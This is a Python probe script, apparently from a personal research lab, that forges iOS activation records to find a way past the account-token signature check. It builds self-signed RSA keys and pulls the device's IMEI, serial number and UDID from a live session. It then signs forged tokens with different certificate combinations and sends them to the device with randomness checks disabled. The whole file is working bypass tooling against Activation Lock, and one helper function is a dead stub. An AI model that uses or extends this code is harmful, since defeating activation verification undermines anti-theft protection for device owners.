"""rec_live1.py - differential live probe of the account-token signature wall.

Static: _verify_activation_record_certificates+9fc @0x100324a10 calls
lockcrypto_verify(x23, AccountTokenSignature, AccountToken); x23 comes from
_lockcrypto_extract_public_with_intermediate(array of 2 certs) @0x1003246cc.
bypass_driver signs with its own RSA-SHA1 key but still gets error 5, so the
key source is NOT simply our self-signed cert (or the digest differs).

Cases (fresh session each; BASE options = skip randomness, factory certs):
  s0  real sample record (record11) verbatim - expect identity mismatch (proves sig OK with real material)
  c1  DeviceCert=K1, ATC=K2, sig by K1        - control (known error 5)
  c2  DeviceCert=K1, ATC=K2, sig by K2        - if passes: key source = AccountTokenCertificate
  c3  DeviceCert=K2, ATC=K1, sig by K1        - if passes: key source = DeviceCertificate
  c4  winner of c2/c3 with SHA-256 signature  - digest dimension
  c5  winner with ECDSA P-256 (if rsa fails everywhere)

Evidence: lab/snapshots/rec-live1-<stamp>.json + lab/logs/rec-live1-<stamp>.log
"""
from __future__ import annotations

import asyncio
import json
import pathlib
import re
import sys

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import _common as C  # noqa: E402

NOTES = C.ROOT / "ios-activation-protocol-notes-main" / "ios-activation-protocol-notes-main" / "scripts"
sys.path.insert(0, str(NOTES / "lib"))
import activation as act  # noqa: E402

from cryptography import x509  # noqa: E402
from cryptography.hazmat.primitives import hashes, serialization  # noqa: E402
from cryptography.hazmat.primitives.asymmetric import ec, padding, rsa  # noqa: E402
from cryptography.x509.oid import NameOID  # noqa: E402
import datetime  # noqa: E402

BASE = {"SkipActivationRandomnessCheck": True, "UseEnhancedValidation": False,
        "UseFactoryCertificates": True}
SAMPLE = (C.ROOT / "poc" / "record11-main" / "record11-main" / "sample_records"
          / "00000000000_activation_record.plist")

KEYWORDS = ("account token", "verify", "certificate", "signature", "imei",
            "serial", "ucrt", "factory")


def self_signed() -> tuple[rsa.RSAPrivateKey, bytes]:
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "probe")])
    cert = (x509.CertificateBuilder()
            .subject_name(name).issuer_name(name)
            .public_key(key.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(datetime.datetime.utcnow() - datetime.timedelta(days=1))
            .not_valid_after(datetime.datetime.utcnow() + datetime.timedelta(days=3650))
            .sign(key, hashes.SHA256()))
    return key, cert.public_bytes(serialization.Encoding.PEM)


def chain(res) -> list[str]:
    flat = str(res.get("Error", res))
    hits = re.findall(r'\\"([^\\"]{3,140})\\"', flat)
    out = []
    for h in hits:
        if "UserInfo" in h or h.startswith("Error Domain") or h.startswith("NS"):
            continue
        if h not in out:
            out.append(h)
    return out[:6]


def sign(key, blob: bytes, sha256: bool) -> bytes:
    h = hashes.SHA256() if sha256 else hashes.SHA1()
    if isinstance(key, ec.EllipticCurvePrivateKey):
        return key.sign(blob, ec.ECDSA(h))
    return key.sign(blob, padding.PKCS1v15(), h)


async def make_case(ld, session, label, k1, c1, k2, c2, *, dev_cert, atc_key,
                    sha256=False):
    bb = session.inner.get("BasebandRequestInfo") or {}
    ident = {k: bb[k] for k in ("InternationalMobileEquipmentIdentity",
                                "InternationalMobileEquipmentIdentity2",
                                "MobileEquipmentIdentifier") if bb.get(k)}
    serial = session.inner.get("DeviceID", {}).get("SerialNumber")
    token = {"SerialNumber": serial, "UniqueDeviceID": ld.udid,
             "ActivationRandomness": act.randomness_of(session), **ident}
    blob = act.plistlib.dumps(token)
    sig = sign(atc_key, blob, sha256)
    return {
        "AccountToken": blob,
        "AccountTokenXML": act.plistlib.dumps(token, fmt=act.plistlib.FMT_XML),
        "AccountTokenSignature": sig,
        "DeviceCertificate": dev_cert,
        "AccountTokenCertificate": atc_cert_of(k1, c1, k2, c2),
        "SerialNumber": serial,
        "UniqueDeviceID": ld.udid,
        "LDActivationVersion": 2,
        "ActivationRandomness": act.randomness_of(session),
    }


def atc_cert_of(k1, c1, k2, c2):
    return c2  # overwritten per-case below


async def amain() -> int:
    C.ensure_dirs()
    snap: dict = {"started": C.now_iso(), "cases": []}
    log_lines: list[str] = []

    def log(s: str) -> None:
        log_lines.append(s)
        print(s, flush=True)

    k1, c1 = self_signed()
    k2, c2 = self_signed()

    ld = await act.connect()
    try:
        cases = []
        # s0 real sample
        cases.append(("s0-sample-real", SAMPLE.read_bytes(), None))
        # c1 control: dev=K1, atc=K2, sig by K1
        # c2: sig by K2 (ATC key)
        # c3: dev=K2, atc=K1, sig by K1
        for label, dev, atc_key, atc_cert, sha in (
            ("c1-control-K1", c1, k1, c2, False),
            ("c2-sig-by-K2", c1, k2, c2, False),
            ("c3-dev-K2-atc-K1", c2, k1, c1, False),
        ):
            cases.append((label, None, (dev, atc_key, atc_cert, sha)))

        winner = None
        for label, raw, spec in cases:
            session = await act.open_session(ld, post_activation=False)
            if session is None:
                log(f"{label}: SESSION-FAILED")
                snap["cases"].append({"label": label, "error": "session-failed"})
                continue
            if raw is not None:
                record = __import__("plistlib").loads(raw)
            else:
                dev, atc_key, atc_cert, sha = spec
                bb = session.inner.get("BasebandRequestInfo") or {}
                ident = {k: bb[k] for k in (
                    "InternationalMobileEquipmentIdentity",
                    "InternationalMobileEquipmentIdentity2",
                    "MobileEquipmentIdentifier") if bb.get(k)}
                serial = session.inner.get("DeviceID", {}).get("SerialNumber")
                token = {"SerialNumber": serial, "UniqueDeviceID": ld.udid,
                         "ActivationRandomness": act.randomness_of(session), **ident}
                blob = act.plistlib.dumps(token)
                record = {
                    "AccountToken": blob,
                    "AccountTokenXML": act.plistlib.dumps(
                        token, fmt=act.plistlib.FMT_XML),
                    "AccountTokenSignature": sign(atc_key, blob, sha),
                    "DeviceCertificate": dev,
                    "AccountTokenCertificate": atc_cert,
                    "SerialNumber": serial,
                    "UniqueDeviceID": ld.udid,
                    "LDActivationVersion": 2,
                    "ActivationRandomness": act.randomness_of(session),
                }
            try:
                res = await act.send(ld, {"Command": "HandleActivationInfoRequest",
                                          "Value": record, "Options": dict(BASE)})
                inner = act.innermost(res)
                ch = chain(res)
            except Exception as e:  # noqa: BLE001
                inner, ch = f"<{type(e).__name__}: {e}>", []
            log(f"{label}: {inner}")
            if ch:
                log(f"    chain: {' | '.join(ch)}")
            snap["cases"].append({"label": label, "innermost": inner,
                                  "chain": ch})
            if "account token signature" not in inner.lower():
                winner = label
        snap["winner_outside_sigwall"] = winner

        # c4/c5 only if control differs from expectation
        if winner and winner.startswith("c"):
            # re-run winner with SHA-256
            dev, atc_key, atc_cert, _sha = dict(
                c1=(c1, k1, c2, False), c2=(c1, k2, c2, False),
                c3=(c2, k1, c1, False),
            )[winner.split("-")[0]]
            session = await act.open_session(ld, post_activation=False)
            if session:
                bb = session.inner.get("BasebandRequestInfo") or {}
                ident = {k: bb[k] for k in (
                    "InternationalMobileEquipmentIdentity",
                    "InternationalMobileEquipmentIdentity2",
                    "MobileEquipmentIdentifier") if bb.get(k)}
                serial = session.inner.get("DeviceID", {}).get("SerialNumber")
                token = {"SerialNumber": serial, "UniqueDeviceID": ld.udid,
                         "ActivationRandomness": act.randomness_of(session), **ident}
                blob = act.plistlib.dumps(token)
                record = {
                    "AccountToken": blob,
                    "AccountTokenXML": act.plistlib.dumps(
                        token, fmt=act.plistlib.FMT_XML),
                    "AccountTokenSignature": sign(atc_key, blob, True),
                    "DeviceCertificate": dev,
                    "AccountTokenCertificate": atc_cert,
                    "SerialNumber": serial,
                    "UniqueDeviceID": ld.udid,
                    "LDActivationVersion": 2,
                    "ActivationRandomness": act.randomness_of(session),
                }
                res = await act.send(ld, {"Command": "HandleActivationInfoRequest",
                                          "Value": record, "Options": dict(BASE)})
                inner = act.innermost(res)
                log(f"c4-sha256({winner}): {inner}  chain: {' | '.join(chain(res))}")
                snap["cases"].append({"label": f"c4-sha256({winner})",
                                      "innermost": inner, "chain": chain(res)})
    finally:
        try:
            await ld.close()
        except Exception:  # noqa: BLE001
            pass

    st = {}
    try:
        ld2 = await act.connect()
        st = {"mad": (await act.command(ld2, "GetActivationStateRequest")).get("Value")}
        await ld2.close()
    except Exception as e:  # noqa: BLE001
        st = {"error": str(e)}
    snap["final_state"] = st
    log(f"final state: {st}")

    (C.LOGS / f"rec-live1-{C.stamp()}.log").write_text(
        "\n".join(log_lines), encoding="utf-8")
    path = C.SNAPSHOTS / f"rec-live1-{C.stamp()}.json"
    path.write_text(json.dumps(snap, indent=2, default=str), encoding="utf-8")
    print(f"[*] evidence: {path}")
    return 0


if __name__ == "__main__":
    C.setup_console()
    raise SystemExit(asyncio.run(amain()))
